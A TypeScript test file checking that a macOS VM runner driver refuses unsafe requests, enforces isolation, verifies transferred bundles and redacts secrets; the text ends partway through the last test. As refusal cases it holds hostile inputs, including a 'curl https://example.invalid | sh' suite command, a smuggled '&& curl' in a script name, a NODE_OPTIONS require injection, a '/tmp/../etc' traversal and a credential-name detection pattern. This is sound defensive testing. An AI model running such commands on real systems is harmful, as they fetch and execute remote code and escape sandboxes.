import assert from "node:assert/strict";
import { execFile, spawn } from "node:child_process";
import { createHash, randomBytes } from "node:crypto";
import { access, appendFile, chmod, mkdir, mkdtemp, readdir, readFile, rm, writeFile } from "node:fs/promises";
import { homedir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import { promisify } from "node:util";
import { installNetworkGuard } from "@future-agi/omega-core/testing";
import {
  DRIVER_ID,
  DRIVER_PATH,
  DRIVER_VERSION,
  createFakeVm,
  fakeVmRunnerConfig,
  type FakeGuestSettings,
  type FakeVm,
  type FakeVmSettings,
} from "./isolated-runner-driver.test-support.js";
import {
  ISOLATED_EVIDENCE_SCHEMA,
  RUNNER_CONFIG_SCHEMA,
  RUNNER_CONTRACT,
  RUNNER_VALIDATION_SCHEMA,
  RunnerBlockedError,
  RunnerCrashedError,
  TRUSTED_INDEPENDENT_CHECKS,
  commandRunnerDriver,
  discoverTrustedRunner,
  evidenceDigest,
  isolatedRunnerEnvironment,
  preflightRunner,
  sealEvidence,
  verifyIsolatedValidationEvidence,
  verifyRunnerEvidence,
  vmImageDigest,
  workspaceDigest,
  type TransferBundle,
} from "./isolated-runner.js";
import { REQUIRED_VALIDATION_SCRIPTS, overallValidation, type ValidationCommandRecord } from "./patch-validation.js";
import { dependencyTreeDigest, type DependencyReport } from "./validation-dependencies.js";
import { EnvironmentFailedError, VALIDATION_PLACEHOLDER_ENV, shortTempRoot, suiteOutputSha256, type AttestedCommand, type CandidateIdentity } from "./validation-environment.js";

installNetworkGuard();

/*
 * Offline tests of the real macOS runner driver (runner/nightwatch-macos-runner.mjs) over a FAKE VM tool. The driver
 * code, request validation, transfer checks, guest agent, and evidence are real; the "VM" is a directory on this Mac
 * and its isolation is simulated. Nothing here is trusted, so nothing here can produce a genuine pass.
 */

const execFileAsync = promisify(execFile);
const FIVE = REQUIRED_VALIDATION_SCRIPTS;
const SUITE_ENVIRONMENT = {
  npm_config_update_notifier: "false",
  npm_config_fund: "false",
  npm_config_audit: "false",
  npm_config_offline: "true",
  CI: "1",
  LC_ALL: "C",
  TZ: "UTC",
  ...VALIDATION_PLACEHOLDER_ENV,
};
const PASSING = "# tests 1\\n# pass 1\\n# fail 0\\n# cancelled 0\\n# skipped 0\\n# todo 0\\n";
const LEAKED_TOKEN = `ghp_${"a".repeat(36)}`;

const SUITE_SCRIPT = `const mode = process.argv[2];
const pass = "${PASSING}";
if (mode === "pass") process.stdout.write(pass);
else if (mode === "fail") { process.stdout.write("# tests 1\\n# pass 0\\n# fail 1\\n"); process.exitCode = 1; }
else if (mode === "hang") setTimeout(() => process.exit(9), 8000);
else if (mode === "leak") { process.stdout.write("token=${LEAKED_TOKEN}\\n" + pass); process.stderr.write("Authorization: Bearer abc.def.ghi\\n"); }
else if (mode === "inspect") {
  const { execFileSync } = await import("node:child_process");
  const fs = await import("node:fs");
  const git = (...args) => { try { return { ok: true, out: execFileSync("git", args, { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"] }).trim() }; } catch (error) { return { ok: false, out: String(error.status) }; } };
  process.stdout.write(JSON.stringify({
    env: Object.keys(process.env).sort(),
    home: process.env.HOME,
    homeEntries: fs.readdirSync(process.env.HOME),
    head: git("rev-parse", "HEAD"),
    status: git("status", "--porcelain=v1", "-uall"),
    diff: git("diff", "--binary", "HEAD"),
    missing: git("cat-file", "-e", "0123456789abcdef0123456789abcdef01234567^{commit}"),
    roots: git("rev-list", "--max-parents=0", "HEAD"),
    shallow: git("rev-parse", "--is-shallow-repository"),
    remotes: git("remote"),
  }) + "\\n" + pass);
}
`;

type Modes = Partial<Record<string, "pass" | "fail" | "hang" | "leak" | "inspect">>;

interface Fixture {
  readonly repo: string;
  readonly candidate: CandidateIdentity;
  readonly dependencies: DependencyReport | null;
}

const GIT_ENV = {
  PATH: "/usr/bin:/bin",
  GIT_CONFIG_GLOBAL: "/dev/null",
  GIT_CONFIG_NOSYSTEM: "1",
  GIT_AUTHOR_NAME: "NightWatch Test",
  GIT_AUTHOR_EMAIL: "test@nightwatch.invalid",
  GIT_COMMITTER_NAME: "NightWatch Test",
  GIT_COMMITTER_EMAIL: "test@nightwatch.invalid",
};

async function git(cwd: string, args: readonly string[]): Promise<string> {
  return (await execFileAsync("git", ["-C", cwd, ...args], { env: { ...GIT_ENV, HOME: cwd } })).stdout.trim();
}

function sha256(value: string | Buffer): string {
  return createHash("sha256").update(value).digest("hex");
}

/** A tiny candidate repository: a base commit and a candidate commit whose five suites run `suite.mjs <mode>`. */
async function candidateFixture(root: string, modes: Modes = {}, options: { readonly dependencies?: boolean } = {}): Promise<Fixture> {
  const repo = join(root, "repo");
  await mkdir(repo);
  await git(repo, ["init", "-q", "-b", "main"]);
  await writeFile(join(repo, "README.md"), "fixture\n");
  await writeFile(join(repo, ".gitignore"), "node_modules/\n");
  await writeFile(join(repo, "suite.mjs"), SUITE_SCRIPT);
  const scripts = Object.fromEntries(FIVE.map((script) => [script, `node suite.mjs ${modes[script] ?? "pass"}`]));
  await writeFile(join(repo, "package.json"), `${JSON.stringify({ name: "fixture", private: true, scripts }, null, 2)}\n`);
  await git(repo, ["add", "-A"]);
  await git(repo, ["commit", "-q", "-m", "base"]);
  const baseRevision = await git(repo, ["rev-parse", "HEAD"]);
  await appendFile(join(repo, "README.md"), "candidate change\n");
  await git(repo, ["commit", "-q", "-am", "candidate"]);
  const candidate = { revision: await git(repo, ["rev-parse", "HEAD"]), tree: await git(repo, ["rev-parse", "HEAD^{tree}"]), baseRevision, patchSha256: "b".repeat(64) };
  let dependencies: DependencyReport | null = null;
  if (options.dependencies) {
    await mkdir(join(repo, "node_modules", "left-pad"), { recursive: true });
    await writeFile(join(repo, "node_modules", "left-pad", "index.js"), "module.exports = (s) => s;\n");
    await writeFile(join(repo, "node_modules", "left-pad", "package.json"), '{"name":"left-pad","version":"1.3.0"}\n');
    const digest = await dependencyTreeDigest(join(repo, "node_modules"));
    dependencies = { status: "verified", code: null, problems: [], lockfileSha256: "a".repeat(64), requiredPackages: 1, absentOptionalPackages: 0, treeSha256: digest.sha256, copied: true };
  }
  return { repo, candidate, dependencies };
}

/** Stages a bundle the way the host does (shallow, remote-free clone plus validation.json), with optional deviations. */
async function stageBundle(
  fixture: Fixture,
  nonce: string,
  options: { readonly depth?: number; readonly edit?: (config: Record<string, unknown>) => void; readonly afterStaging?: (workspace: string) => Promise<void> } = {},
): Promise<TransferBundle> {
  const directory = await mkdtemp(join(await shortTempRoot(), "nwr-"));
  await chmod(directory, 0o700);
  const workspace = join(directory, "workspace");
  await execFileAsync("git", ["-c", "protocol.file.allow=always", "clone", "--quiet", "--depth", String(options.depth ?? 1), "--no-tags", "--template=", `file://${fixture.repo}`, workspace], { env: { ...GIT_ENV, HOME: directory } });
  await git(workspace, ["remote", "set-head", "origin", "--delete"]);
  await git(workspace, ["remote", "remove", "origin"]);
  await rm(join(workspace, ".git", "logs"), { recursive: true, force: true });
  if (fixture.dependencies) await execFileAsync("/bin/cp", ["-cR", join(fixture.repo, "node_modules"), join(workspace, "node_modules")]);
  const config: Record<string, unknown> = {
    schema: RUNNER_VALIDATION_SCHEMA,
    nonce,
    candidate: fixture.candidate,
    dependencies: { lockfileSha256: fixture.dependencies?.lockfileSha256 ?? null, treeSha256: fixture.dependencies?.treeSha256 ?? null },
    suites: FIVE.map((script) => ({ script, command: ["npm", "run", "--silent", script] })),
    timeoutMs: 60_000,
    environment: { ...SUITE_ENVIRONMENT },
    network: "none",
    home: "disposable",
  };
  options.edit?.(config);
  const body = `${JSON.stringify(config, null, 2)}\n`;
  await writeFile(join(directory, "validation.json"), body, { mode: 0o600 });
  const bundle = { directory, workspace: "workspace" as const, configFile: "validation.json" as const, workspaceSha256: (await workspaceDigest(workspace)).sha256, configSha256: sha256(body) };
  await options.afterStaging?.(workspace);
  return bundle;
}

function vmBlock(vm: FakeVm): Record<string, unknown> {
  return fakeVmRunnerConfig(vm).vm as unknown as Record<string, unknown>;
}

interface DriverAnswer {
  readonly code: number | null;
  readonly stdout: string;
  readonly stderr: string;
  readonly json: Record<string, any> | null;
}

/** Runs the real driver program exactly as the host does: `<driver> <op>`, JSON on stdin, a minimal environment. */
function callDriver(
  vm: FakeVm,
  op: string,
  payload: Record<string, unknown> = {},
  options: { readonly raw?: string; readonly args?: readonly string[]; readonly killAfterMs?: number; readonly killSignal?: NodeJS.Signals } = {},
): Promise<DriverAnswer> {
  return new Promise((done) => {
    const child = spawn(DRIVER_PATH, [...(options.args ?? [op])], {
      env: { PATH: "/usr/bin:/bin:/usr/sbin:/sbin:/opt/homebrew/bin:/usr/local/bin", HOME: homedir(), LANG: "C", LC_ALL: "C" },
      stdio: ["pipe", "pipe", "pipe"],
    });
    let stdout = "";
    let stderr = "";
    child.stdout.on("data", (chunk: Buffer) => (stdout += chunk.toString("utf8")));
    child.stderr.on("data", (chunk: Buffer) => (stderr += chunk.toString("utf8")));
    if (options.killAfterMs !== undefined) setTimeout(() => child.kill(options.killSignal ?? "SIGTERM"), options.killAfterMs);
    child.on("close", (code) => {
      let json: Record<string, any> | null = null;
      try {
        json = JSON.parse(stdout) as Record<string, any>;
      } catch {
        json = null;
      }
      done({ code, stdout, stderr, json });
    });
    child.stdin.end(options.raw ?? JSON.stringify({ contract: RUNNER_CONTRACT, op, vm: vmBlock(vm), ...payload }));
  });
}

function nonce(): string {
  return randomBytes(16).toString("hex");
}

async function openSession(vm: FakeVm): Promise<{ sessionId: string; nonce: string }> {
  const fresh = nonce();
  const opened = await callDriver(vm, "open", { nonce: fresh, runnerId: DRIVER_ID });
  assert.equal(opened.code, 0, opened.stderr);
  return { sessionId: opened.json!.sessionId as string, nonce: fresh };
}

async function withFakeVm(settings: FakeVmSettings, run: (vm: FakeVm, root: string) => Promise<void>): Promise<void> {
  const vm = await createFakeVm(settings);
  const root = await mkdtemp(join(await shortTempRoot(), "nwt-"));
  const stagesBefore = (await readdir(await shortTempRoot())).filter((entry) => entry.startsWith("nwr-") || entry.startsWith("nwk-"));
  try {
    await run(vm, root);
    assert.deepEqual(await vm.vms(), [], "a VM was left behind");
  } finally {
    await vm.cleanup();
    await rm(root, { recursive: true, force: true });
    for (const entry of (await readdir(await shortTempRoot())).filter((name) => name.startsWith("nwr-") && !stagesBefore.includes(name))) {
      await rm(join(await shortTempRoot(), entry), { recursive: true, force: true });
    }
  }
}

function exited(code: number, kind: string): (answer: DriverAnswer, pattern: RegExp, label: string) => void {
  return (answer, pattern, label) => {
    assert.equal(answer.code, code, `${label}: expected ${kind} (exit ${code}), got exit ${String(answer.code)} ${answer.stdout} ${answer.stderr}`);
    assert.equal(answer.stdout, "", `${label}: ${kind} must not answer`);
    assert.match(answer.stderr, pattern, label);
  };
}
const refused = exited(2, "a refusal");
const blocked = exited(3, "blocked");
const stopped = exited(130, "interrupted");
const failedExit = exited(1, "a failure");

interface SessionState {
  readonly phase: string;
  readonly transitions: { phase: string; reason?: string }[];
  readonly vmDestroyed: boolean;
  readonly answered: boolean;
  readonly cleanupError?: string;
  readonly nonce: string;
}

async function readState(vm: FakeVm, sessionId: string): Promise<SessionState> {
  return JSON.parse(await readFile(join(vm.stateDirectory, "sessions", `${sessionId}.json`), "utf8")) as SessionState;
}

async function sessionFiles(vm: FakeVm): Promise<string[]> {
  return (await readdir(join(vm.stateDirectory, "sessions")).catch(() => [] as string[])).sort();
}

/** Waits (briefly) for every fixture suite process to be gone; a survivor fails the test. */
async function assertNoSuiteProcesses(label: string): Promise<void> {
  for (let waited = 0; ; waited += 200) {
    const found = await execFileAsync("/usr/bin/pgrep", ["-f", "suite.mjs (hang|pass|fail|leak|inspect)"]).then((result) => result.stdout.trim(), () => "");
    if (found === "") return;
    assert.ok(waited < 10_000, `${label}: suite processes survived: ${found}`);
    await new Promise((wake) => setTimeout(wake, 200));
  }
}

test("[simulated VM] the driver refuses malformed requests, unapproved commands, paths, environment overrides, and extra scripts", async () => {
  await withFakeVm({}, async (vm, root) => {
    refused(await callDriver(vm, "shell"), /usage/, "unknown op");
    refused(await callDriver(vm, "describe", {}, { args: ["describe", "--verbose"] }), /usage/, "extra argument");
    refused(await callDriver(vm, "describe", {}, { raw: "not json" }), /not JSON/, "not JSON");
    refused(await callDriver(vm, "describe", {}, { raw: JSON.stringify({ contract: "other/v9", op: "describe", vm: vmBlock(vm) }) }), /must be a nightwatch-isolated-runner\/v1 describe request/, "contract");
    refused(await callDriver(vm, "describe", {}, { raw: JSON.stringify({ contract: RUNNER_CONTRACT, op: "open", vm: vmBlock(vm) }) }), /describe request/, "op mismatch");
    refused(await callDriver(vm, "describe", { command: "/bin/sh -c anything" }), /unexpected fields: command/, "extra command field");
    refused(await callDriver(vm, "describe", { vm: { ...vmBlock(vm), args: ["--dir=/:/host"] } }), /vm has unexpected fields: args/, "VM tool arguments");
    refused(await callDriver(vm, "describe", { vm: { ...vmBlock(vm), tool: "tart" } }), /vm.tool must be a normalized absolute path/, "relative tool");
    refused(await callDriver(vm, "describe", { vm: { ...vmBlock(vm), stateDirectory: "/tmp/../etc" } }), /stateDirectory must be a normalized absolute path/, "path traversal");
    refused(await callDriver(vm, "open", { nonce: nonce(), runnerId: "someone-else" }), /this driver is nightwatch-macos-vm/, "runner id");
    refused(await callDriver(vm, "open", { nonce: "short", runnerId: DRIVER_ID }), /nonce is malformed/, "nonce");

    const described = await callDriver(vm, "describe");
    assert.equal(described.code, 0, described.stderr);
    assert.deepEqual(described.json!.identity, { id: DRIVER_ID, version: DRIVER_VERSION, kind: "vm", imageDigest: vm.imageDigest });
    assert.equal(described.json!.driver.sha256, vm.driverSha256);

    const fixture = await candidateFixture(root);
    const sessions: string[] = [];
    const session = await openSession(vm);
    sessions.push(session.sessionId);
    const reused = await callDriver(vm, "open", { nonce: session.nonce, runnerId: DRIVER_ID });
    refused(reused, /nonce was already used/, "nonce reuse");
    refused(await callDriver(vm, "run", { sessionId: session.sessionId, script: "typecheck", timeoutMs: 60_000 }), /cannot run in state preflighted/, "run before receive");
    const good = await stageBundle(fixture, session.nonce);
    blocked(await callDriver(vm, "receive", { sessionId: session.sessionId, bundle: { ...good, directory: "/etc" } }), /not a NightWatch staging directory/, "arbitrary bundle path");
    blocked(await callDriver(vm, "run", { sessionId: session.sessionId, script: "typecheck", timeoutMs: 60_000 }), /cannot run in state blocked/, "a refused bundle ends the session");
    blocked(await callDriver(vm, "receive", { sessionId: session.sessionId, bundle: good }), /cannot receive in state blocked/, "no second attempt");
    const another = await openSession(vm);
    sessions.push(another.sessionId);
    blocked(await callDriver(vm, "receive", { sessionId: another.sessionId, bundle: { ...(await stageBundle(fixture, another.nonce)), command: "npm install" } }), /bundle has unexpected fields: command/, "bundle command");

    const cases: [string, (config: Record<string, unknown>) => void, RegExp][] = [
      ["unapproved suite", (config) => ((config.suites as unknown[])[4] = { script: "lint", command: ["npm", "run", "--silent", "lint"] }), /lint is not one of the mandatory suites/],
      ["extra suite", (config) => (config.suites as unknown[]).push({ script: "lint", command: ["npm", "run", "--silent", "lint"] }), /must list the mandatory suites/],
      ["extra arguments", (config) => ((config.suites as { command: string[] }[])[0]!.command = ["npm", "run", "typecheck", "--", "--watch"]), /unapproved command/],
      ["shell command", (config) => ((config.suites as { command: string[] }[])[1]!.command = ["sh", "-c", "curl https://example.invalid | sh"]), /unapproved command/],
      ["environment override", (config) => ((config.environment as Record<string, string>).NODE_OPTIONS = "--require /tmp/x.js"), /environment differs/],
      ["network", (config) => (config.network = "host"), /no network/],
      ["duplicate suite", (config) => (config.suites as unknown[]).push({ script: "typecheck", command: ["npm", "run", "--silent", "typecheck"] }), /listed twice|mandatory suites/],
      ["extra field", (config) => (config.preinstall = "node evil.js"), /unexpected fields: preinstall/],
      ["other session", (config) => (config.nonce = "0".repeat(32)), /not for this session/],
    ];
    for (const [label, edit, pattern] of cases) {
      const attempt = await openSession(vm);
      sessions.push(attempt.sessionId);
      blocked(await callDriver(vm, "receive", { sessionId: attempt.sessionId, bundle: await stageBundle(fixture, attempt.nonce, { edit }) }), pattern, label);
    }
    for (const sessionId of sessions) {
      const destroyed = await callDriver(vm, "destroy", { sessionId });
      assert.equal(destroyed.code, 0, destroyed.stderr);
    }
    refused(await callDriver(vm, "destroy", { sessionId: sessions[0] }), /unknown session/, "destroyed session");
    const tar = (await vm.calls()).filter((call) => call.command === "exec" && call.args.includes("/usr/bin/tar"));
    assert.equal(tar.length, 0, "no refused bundle was ever copied into a VM");
    assert.ok((await vm.calls()).filter((call) => call.command === "run").every((call) => !call.args.some((arg) => arg.startsWith("--dir"))), "no host directory is ever shared");
  });
});

test("[simulated VM] a full session through the host: real driver program, fake VM, shallow candidate works, never trusted", async () => {
  await withFakeVm({}, async (vm, root) => {
    const fixture = await candidateFixture(root, { "test:app": "inspect", "test:coding": "leak" }, { dependencies: true });
    const config = fakeVmRunnerConfig(vm);
    const factory = isolatedRunnerEnvironment({ runner: { config } });
    const preflight = await factory.preflight!();
    assert.equal(preflight.status, "passed", preflight.reason ?? "");
    assert.equal(preflight.details.trusted, false, "a configuration not loaded from an operator file is never trusted");
    const checks = preflight.details.checks as { name: string; ok: boolean; basis: string }[];
    assert.deepEqual(
      checks.filter((check) => check.basis === "independent").map((check) => check.name),
      ["driver-digest", "vm-tool-digest", "vm-image-identity", "runner-available", "fresh-response", "host-witness", "host-canary-disclosure"],
    );
    assert.ok(checks.filter((check) => check.basis === "driver-attested").map((check) => check.name).includes("external-network"));

    const environment = await factory({ clonePath: fixture.repo, deniedPaths: [], readOnlyPaths: [], timeoutMs: 60_000, candidate: fixture.candidate, dependencies: fixture.dependencies, scripts: FIVE });
    assert.equal(environment.info.real, false);
    const outputs = new Map<string, { stdout: string; stderr: string; exitCode: number | null }>();
    const commands: AttestedCommand[] = [];
    for (const script of FIVE) {
      const result = await environment.run(script, 60_000);
      assert.equal(result.exitCode, 0, `${script}: ${result.stderr}`);
      outputs.set(script, result);
      commands.push({ script, status: "passed", exitCode: 0, timedOut: false, durationMs: 1, outputSha256: suiteOutputSha256(result.stdout, result.stderr), summary: "ok", reason: null });
    }
    await assert.rejects(environment.run("typecheck", 60_000), /twice/);

    const inspected = JSON.parse(outputs.get("test:app")!.stdout.split("\n")[0]!) as Record<string, any>;
    assert.deepEqual(inspected.head, { ok: true, out: fixture.candidate.revision }, "rev-parse HEAD works on the shallow candidate");
    assert.deepEqual(inspected.status, { ok: true, out: "" }, "git status is clean");
    assert.deepEqual(inspected.diff, { ok: true, out: "" }, "git diff HEAD works");
    assert.equal(inspected.missing.ok, false, "an unknown revision is reported missing, as the suites expect");
    assert.deepEqual(inspected.roots, { ok: true, out: fixture.candidate.revision }, "history stops at the candidate commit");
    assert.deepEqual(inspected.shallow, { ok: true, out: "true" });
    assert.deepEqual(inspected.remotes, { ok: true, out: "" }, "no remote is transferred");
    assert.equal((inspected.env as string[]).some((name) => /NODE_OPTIONS|FAKE_VM|SSH_AUTH_SOCK|AWS_|GITHUB_TOKEN/.test(name)), false, (inspected.env as string[]).join(","));
    assert.match(inspected.home as string, /\/nightwatch\/home$/);
    const leaked = outputs.get("test:coding")!;
    assert.equal(`${leaked.stdout}${leaked.stderr}`.includes(LEAKED_TOKEN), false, "suite output is redacted");
    assert.match(leaked.stdout, /\[redacted\]/);
    assert.equal(leaked.stderr.includes("abc.def.ghi"), false);

    const attestation = await environment.attest!(commands);
    assert.deepEqual(attestation.problems, []);
    assert.equal(attestation.verified, true);
    assert.equal(attestation.real, false, "an untrusted runner's evidence is never real");
    const record = attestation.record as Record<string, any>;
    assert.equal(record.trusted, false);
    assert.equal(record.simulated, true);
    assert.deepEqual(record.driver, { command: DRIVER_PATH, sha256: vm.driverSha256, basis: "independent" });
    assert.deepEqual(record.vm, { image: "nightwatch-fake-image", toolSha256: vm.toolSha256, imageDigest: vm.imageDigest, basis: "independent" });
    assert.equal(record.session.unique, true);
    assert.ok((record.isolation.independent as string[]).includes("host-witness"));
    assert.ok((record.isolation.driverAttested as string[]).includes("nested-seatbelt"));
    assert.equal(record.transfer.runnerMatch, "driver-attested");
    assert.deepEqual(verifyIsolatedValidationEvidence(record, FIVE), []);

    const records: ValidationCommandRecord[] = FIVE.map((script) => ({
      script, command: `npm run --silent ${script}`, required: true, requires: [], status: "passed", exitCode: 0, timedOut: false, durationMs: 1,
      stdoutBytes: 0, stderrBytes: 0, outputSha256: "0".repeat(64), summary: "", reason: null, tests: null, refusals: [], simulated: false,
    }));
    assert.equal(overallValidation(records, environment.info, attestation), "simulated", "a simulated VM can never produce a genuine pass");
    await environment.dispose();
  });
});

test("[simulated VM] transfer integrity: candidate and dependency mismatches, a changed or tampered bundle, and missing or extra Git history are refused", async () => {
  await withFakeVm({}, async (vm, root) => {
    const fixture = await candidateFixture(root, {}, { dependencies: true });
    const cases: [string, FakeVmSettings, Parameters<typeof stageBundle>[2], RegExp][] = [
      ["candidate mismatch", {}, { edit: (config) => (config.candidate = { ...fixture.candidate, revision: fixture.candidate.baseRevision }) }, /guest HEAD is [0-9a-f]{40}, not candidate/],
      ["dependency mismatch", {}, { edit: (config) => (config.dependencies = { lockfileSha256: "a".repeat(64), treeSha256: "c".repeat(64) }) }, /node_modules does not match the verified dependency digest/],
      ["changed after staging", {}, { afterStaging: (workspace) => appendFile(join(workspace, "README.md"), "edited after staging\n") }, /does not match bundle.workspaceSha256/],
      ["tampered in transit", { tamper: "workspace" }, {}, /guest workspace differs from what was sent/],
      ["dependencies tampered in transit", { tamper: "dependencies" }, {}, /guest node_modules differs from the verified dependency tree/],
      ["missing Git objects", { tamper: "missing-objects" }, {}, /Git objects are missing or corrupt/],
      ["extra history", {}, { depth: 2 }, /holds 2 commits.*history beyond the candidate commit was transferred/],
    ];
    for (const [label, settings, options, pattern] of cases) {
      await vm.configure(settings);
      const session = await openSession(vm);
      const answer = await callDriver(vm, "receive", { sessionId: session.sessionId, bundle: await stageBundle(fixture, session.nonce, options) });
      blocked(answer, pattern, label);
      assert.equal((await readState(vm, session.sessionId)).vmDestroyed, true, `${label}: the VM is torn down at once`);
      blocked(await callDriver(vm, "run", { sessionId: session.sessionId, script: "typecheck", timeoutMs: 60_000 }), /cannot run in state blocked/, `${label}: no suite may run`);
      assert.equal((await callDriver(vm, "destroy", { sessionId: session.sessionId })).code, 0);
    }

    await vm.configure({});
    const session = await openSession(vm);
    const accepted = await callDriver(vm, "receive", { sessionId: session.sessionId, bundle: await stageBundle(fixture, session.nonce) });
    assert.equal(accepted.code, 0, accepted.stderr);
    assert.equal(accepted.json!.headRevision, fixture.candidate.revision);
    assert.equal(accepted.json!.dependencyTreeSha256, fixture.dependencies!.treeSha256);
    assert.equal((await callDriver(vm, "destroy", { sessionId: session.sessionId })).code, 0);

    const factory = isolatedRunnerEnvironment({ runner: { config: fakeVmRunnerConfig(vm) } });
    await assert.rejects(
      factory({ clonePath: fixture.repo, deniedPaths: [], readOnlyPaths: [], timeoutMs: 60_000, candidate: { ...fixture.candidate, tree: "e".repeat(40) }, dependencies: fixture.dependencies, scripts: FIVE }),
      /not exactly the candidate commit/,
      "the host refuses to stage a candidate that does not match before any VM is opened",
    );
  });
});

test("[simulated VM] one execution per suite, timeouts, interruptions, redaction, and complete sealed evidence", async () => {
  await withFakeVm({}, async (vm, root) => {
    const fixture = await candidateFixture(root, { "test:app": "hang", "test:approvals": "leak", "test:investigate": "fail" });
    const session = await openSession(vm);
    const received = await callDriver(vm, "receive", { sessionId: session.sessionId, bundle: await stageBundle(fixture, session.nonce) });
    assert.equal(received.code, 0, received.stderr);
    const run = (script: string, timeoutMs = 60_000, extra: Record<string, unknown> = {}) => callDriver(vm, "run", { sessionId: session.sessionId, script, timeoutMs, ...extra });

    refused(await run("test:evil"), /not one of the mandatory suites/, "unapproved script");
    refused(await run("typecheck && curl example.invalid"), /not one of the mandatory suites/, "shell in a script name");
    refused(await run("typecheck", 60_000, { env: { NODE_OPTIONS: "--inspect" } }), /unexpected fields: env/, "environment override");
    refused(await run("typecheck", 60_000, { cwd: "/" }), /unexpected fields: cwd/, "working directory");
    refused(await run("typecheck", 10 * 60 * 60_000), /out of range/, "timeout beyond the session's");

    const first = await run("typecheck");
    assert.equal(first.code, 0, first.stderr);
    assert.equal(first.json!.exitCode, 0);
    refused(await run("typecheck"), /already ran in this session/, "second execution");

    const hung = await run("test:app", 1500);
    assert.equal(hung.code, 0, hung.stderr);
    assert.deepEqual([hung.json!.exitCode, hung.json!.timedOut], [null, true]);

    const leak = await run("test:approvals");
    assert.equal(leak.json!.exitCode, 0);
    assert.equal(JSON.stringify(leak.json).includes(LEAKED_TOKEN), false);

    await vm.configure({ crash: { command: "run", at: 4 } });
    const crashed = await run("test:investigate");
    assert.equal(crashed.code, 0, crashed.stderr);
    assert.equal(crashed.json!.interrupted, true, "a lost VM is reported as an interruption, not a result");
    await vm.configure({});
    stopped(await run("test:investigate"), /cannot run in state interrupted/, "an interrupted session runs nothing more");
    assert.equal((await readState(vm, session.sessionId)).vmDestroyed, true, "the lost VM is torn down");

    const finished = await callDriver(vm, "finish", { sessionId: session.sessionId });
    assert.equal(finished.code, 0, finished.stderr);
    const evidence = finished.json!;
    assert.equal(evidence.evidenceSha256, evidenceDigest(evidence));
    assert.equal(evidence.completed, false, "an interrupted session is never complete");
    assert.equal(evidence.driverSha256, vm.driverSha256);
    assert.equal(evidence.vmToolSha256, vm.toolSha256);
    assert.deepEqual(evidence.runner, { id: DRIVER_ID, version: DRIVER_VERSION, kind: "vm", imageDigest: vm.imageDigest });
    assert.deepEqual((evidence.suites as { script: string }[]).map((suite) => suite.script), ["typecheck", "test:app", "test:approvals"]);
    assert.equal(evidence.suites[0].outputSha256, suiteOutputSha256(first.json!.stdout as string, first.json!.stderr as string));
    assert.equal(evidence.phase, "interrupted");
    stopped(await run("test:coding"), /cannot run in state interrupted/, "no suite after finish");
    refused(await callDriver(vm, "finish", { sessionId: session.sessionId }), /evidence was already issued/, "evidence is issued once");

    const expectation = {
      nonce: session.nonce,
      sessionId: session.sessionId,
      runner: { id: DRIVER_ID, version: DRIVER_VERSION, kind: "vm" as const, imageDigest: vm.imageDigest },
      candidate: fixture.candidate,
      workspaceSha256: received.json!.workspaceSha256 as string,
      dependencyTreeSha256: null,
      observed: [{ script: "typecheck", exitCode: 0, timedOut: false, outputSha256: evidence.suites[0].outputSha256 as string }],
      notBefore: new Date(Date.now() - 600_000),
      notAfter: new Date(),
      driverSha256: vm.driverSha256,
      vmToolSha256: vm.toolSha256,
    };
    assert.ok(verifyRunnerEvidence(evidence, expectation).includes("incomplete: the runner did not mark its evidence complete"));
    assert.ok(verifyRunnerEvidence(evidence, { ...expectation, driverSha256: "f".repeat(64) }).some((problem) => /different driver program/.test(problem)));
    assert.ok(verifyRunnerEvidence(evidence, { ...expectation, vmToolSha256: "f".repeat(64) }).some((problem) => /different VM tool/.test(problem)));
    assert.ok(verifyRunnerEvidence({ ...evidence, completed: true }, expectation).some((problem) => problem.startsWith("tampered")));
    assert.equal((await callDriver(vm, "destroy", { sessionId: session.sessionId })).code, 0);

    const second = await openSession(vm);
    assert.equal((await callDriver(vm, "receive", { sessionId: second.sessionId, bundle: await stageBundle(fixture, second.nonce) })).code, 0);
    const killed = await callDriver(vm, "run", { sessionId: second.sessionId, script: "test:app", timeoutMs: 30_000 }, { killAfterMs: 2000 });
    assert.equal(killed.code, 130, `the driver reports its own interruption: ${killed.stderr}`);
    assert.match(killed.stderr, /interrupted by SIGTERM; cleaned up/);
    assert.equal((await readState(vm, second.sessionId)).phase, "interrupted");
    assert.equal((await readState(vm, second.sessionId)).vmDestroyed, true, "an interrupted driver tears its VM down before exiting");
    await assertNoSuiteProcesses("after SIGTERM");
    const afterKill = await callDriver(vm, "finish", { sessionId: second.sessionId });
    assert.equal(afterKill.json!.completed, false);
    assert.deepEqual(afterKill.json!.suites, [], "an interrupted suite leaves no result");
    assert.equal((await callDriver(vm, "destroy", { sessionId: second.sessionId })).code, 0);
  });
});

test("[simulated VM] preflight through the real driver: isolation failures are caught, and the host checks the driver, tool, and image pins itself", async () => {
  await withFakeVm({}, async (vm) => {
    const config = fakeVmRunnerConfig(vm);
    const failures = async (settings: FakeVmSettings, configured = config) => {
      await vm.configure(settings);
      const result = await preflightRunner(commandRunnerDriver(configured), configured, false);
      assert.equal(result.trusted, false);
      return result;
    };
    const clean = await failures({});
    assert.equal(clean.status, "passed", clean.reason ?? "");

    const failed = (result: Awaited<ReturnType<typeof failures>>) => result.checks.filter((check) => !check.ok).map((check) => check.name);
    assert.deepEqual(failed(await failures({ guest: { network: "open" } })), ["external-network"], "network escape");
    const shared = await failures({ guest: { loopback: "shared" } });
    assert.deepEqual(failed(shared), ["host-witness", "private-loopback"], "a VM that reaches host listeners");
    assert.equal(shared.checks.find((check) => check.name === "host-witness")!.basis, "independent");
    assert.ok(failed(await failures({ guest: { hostFiles: "exposed" } })).includes("host-filesystem"), "protected host files visible");
    assert.deepEqual(failed(await failures({ guest: { nestedSeatbelt: false } })), ["nested-seatbelt"], "nested Seatbelt refused");
    assert.deepEqual(failed(await failures({ bootFails: true })), ["preflight-probes"], "VM does not boot");

    await vm.configure({});
    const callsBefore = (await vm.calls()).length;
    const wrongDriver = await failures({}, { ...config, commandSha256: "f".repeat(64) });
    assert.deepEqual(wrongDriver.checks.map((check) => [check.name, check.ok, check.basis]), [["driver-digest", false, "independent"]]);
    await assert.rejects(commandRunnerDriver({ ...config, commandSha256: "f".repeat(64) }).describe(), /pinned SHA-256/);
    const wrongTool = await failures({}, { ...config, vm: { ...config.vm!, toolSha256: "f".repeat(64) } });
    assert.deepEqual(failed(wrongTool), ["vm-tool-digest"]);
    assert.equal((await vm.calls()).length, callsBefore, "neither the driver nor the VM tool ran with a wrong pin");
